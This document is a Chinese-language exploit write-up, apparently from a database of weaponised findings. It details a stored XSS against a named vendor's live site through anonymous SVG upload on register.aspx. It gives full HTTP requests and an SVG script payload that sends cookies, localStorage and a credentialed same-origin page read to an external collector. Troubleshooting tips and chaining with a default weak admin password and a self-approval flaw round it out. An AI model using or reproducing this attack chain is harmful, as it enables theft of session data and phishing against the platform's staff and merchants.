# fenrunbao 报单表单 register.aspx 匿名 SVG 上传 → 厂商主域同源存储型 XSS（浏览器实测执行 + 同源凭据读取与数据外带）

> 本条目是同库条目 `fenrunbao-wdsdm-register-aspx-arbitrary-ext-upload-same-orig`（id=563）的武器化实证升级：
> 那条证明了「非脚本后缀任意落盘 + 同源回读」并把存储型 XSS 列为预期价值；本条用 .svg + 内嵌 JS 在真实浏览器里把它打穿并完成数据外带。

## 适用面
- 允许匿名 multipart 上传、服务端自生成文件名但扩展名原样保留的 ASP.NET WebForms 表单；
- 静态处理器按扩展名回 Content-Type（.svg → image/svg+xml）且响应无 CSP；
- 品牌主域上有这种上传点的厂商，可作为存储型 XSS / 钓鱼托管载体打其主域下的任意会话。

## 前置条件
1. 公开报单页可匿名提交：`GET /register.aspx?jg=<机构号>` → 200，含 `__VIEWSTATE`、隐藏域 `dailishang`、文件域 PictureFile1-3；
2. `.svg` 不在拒止名单（脚本后缀 .aspx/.asp/.ashx/.asmx 被主机层文件系统拒止——RCE 别再试）；
3. 受害者（平台工作人员/商户）用浏览器直接打开落盘的 .svg URL 即触发，投放零交互门槛。

## 攻击链复现

### 1) 拉表单、回填隐藏域
```
GET /register.aspx?jg=JG000010 HTTP/1.1
Host: wdsdm.fenrunbao.cn
```
→ 200；提取 `__VIEWSTATE`、`__VIEWSTATEGENERATOR=799CC77D`、`dailishang=JG000010`、`type=企业`、文件域 PictureFile1-3。

### 2) 匿名 POST 上传带 script 的 SVG
```
POST /register.aspx?jg=JG000010 HTTP/1.1
Host: wdsdm.fenrunbao.cn
Content-Type: multipart/form-data; boundary=X

[第 1 步全部隐藏域原值回填]
shname=expSVG3&mobile=13800001234&email=exp@example.com
PictureFile1=banner3.svg (Content-Type: image/svg+xml):
<svg><text id=st>验证中</text><script>
document.getElementById('st').textContent='XSS_RAN_OK_'+document.domain;
new Image().src='https://<HTTPS收集器>/cb?tag=exp&d='+encodeURIComponent(JSON.stringify({cookie:document.cookie,url:location.href,dom:document.domain,ls:JSON.stringify(localStorage)}));
fetch('/register_info.aspx?jg=JG000010',{credentials:'include'}).then(r=>r.text()).then(t=>fetch('https://<HTTPS收集器>/cb2?tag=exp&len='+t.length+'&head='+encodeURIComponent(t.slice(0,180))));
</script></svg>
```
→ 200 `javascript:window.alert('提交成功，请耐心等待工作人员审核。');location.href='register_info.aspx?jg=JG000010'`
文件落盘：`/upload/news/A_<yyyyMMddHHmmss>.svg`

### 3) 确认同源回读且为可执行类型
```
GET /upload/news/A_20261104053932.svg HTTP/1.1
Host: wdsdm.fenrunbao.cn
```
→ 200 Content-Type: image/svg+xml（1050B，正文含完整 script 载荷；响应无 CSP 头）

### 4) 浏览器实测执行
```
Chrome headless --dump-dom https://wdsdm.fenrunbao.cn/upload/news/A_20261104053932.svg
```
→ DOM 输出含 `XSS_RAN_OK_wdsdm.fenrunbao.cn`（SVG 内 JS 已在主域源内运行并改写 DOM）

### 5) 外带取证（HTTPS 收集器，webhook.site 即可）
收集器应收到两条 beacon：
- `/cb?tag=exp&d={"cookie":"","url":"https://wdsdm.fenrunbao.cn/upload/news/A_....svg","dom":"wdsdm.fenrunbao.cn","ls":"{}"}`
- `/cb2?tag=exp&len=1219184&head=<同源 fetch 的 /register_info.aspx 页面头 180 字符>`

第 2 条意味着：登录态受害者打开该链接 → 页面 JS 以其凭据 credentials:include 同源读取 1.2MB 平台页全文并外带，等效泄露其会话可见数据（本实例同源 fetch 的是 /register_info.aspx?jg=JG000010）。

## 判据（什么算命中）
- 第 2 步返回「提交成功」+ 第 3 步 200 image/svg+xml 且无 CSP → 同源可执行托管成立；
- 第 4 步 dump-dom 出现 `XSS_RAN_OK_<domain>` → 浏览器内真实执行坐实（存储型 XSS 成立）；
- 第 5 步收集器收到 beacon → 外带链路成立。

## 失败时的常见原因
- 收集器用 http:// → https 主域下被混合内容升级拦截，**必须用 https 收集器**；
- 本机/平台代理对目标 TLS 握手失败 → requests 直连 `trust_env=False`；
- 落盘 404 → 时间戳猜偏：落盘名为 `A_<服务端落盘时刻时间戳>`，按 POST 返回前后扩窗重试，或用后台会话读 images1 隐藏域确定性获取（后台为公开默认弱口令，见同库 id=561）；
- 浏览器不执行 → 检查响应是否新加 CSP 头或 Content-Type 变化（这是证伪条件，出现即本结论失效）；
- `__VIEWSTATE` 未回填/过期 → 提交按钮事件不触发，现场 GET 后立即 POST。

## 阴性边界（别再走的路）
- `.aspx/.asp/.ashx/.asmx`：主机防护文件系统层按扩展名拒止（500 UnauthorizedAccessException）→ RCE 判死；
- `.asa/.shtml`：提交返回成功但落盘文件未在预期路径出现 → 同样没有脚本执行面，别再试。

## 影响定性
- 品牌域存储型 XSS：任意访问者（含平台工作人员）打开即被同源读数据 + 外带；
- 钓鱼载体：同上传点可托管 text/html 钓鱼页（Content-Type:text/html 已在 id=563 证实）；
- 与同库写侧条目 `fenrunbao-wdsd-myshanghuadd-recflg-self-approve`（免登录投递→代理商自批）可组合成全程无平台人工参与的进件闭环。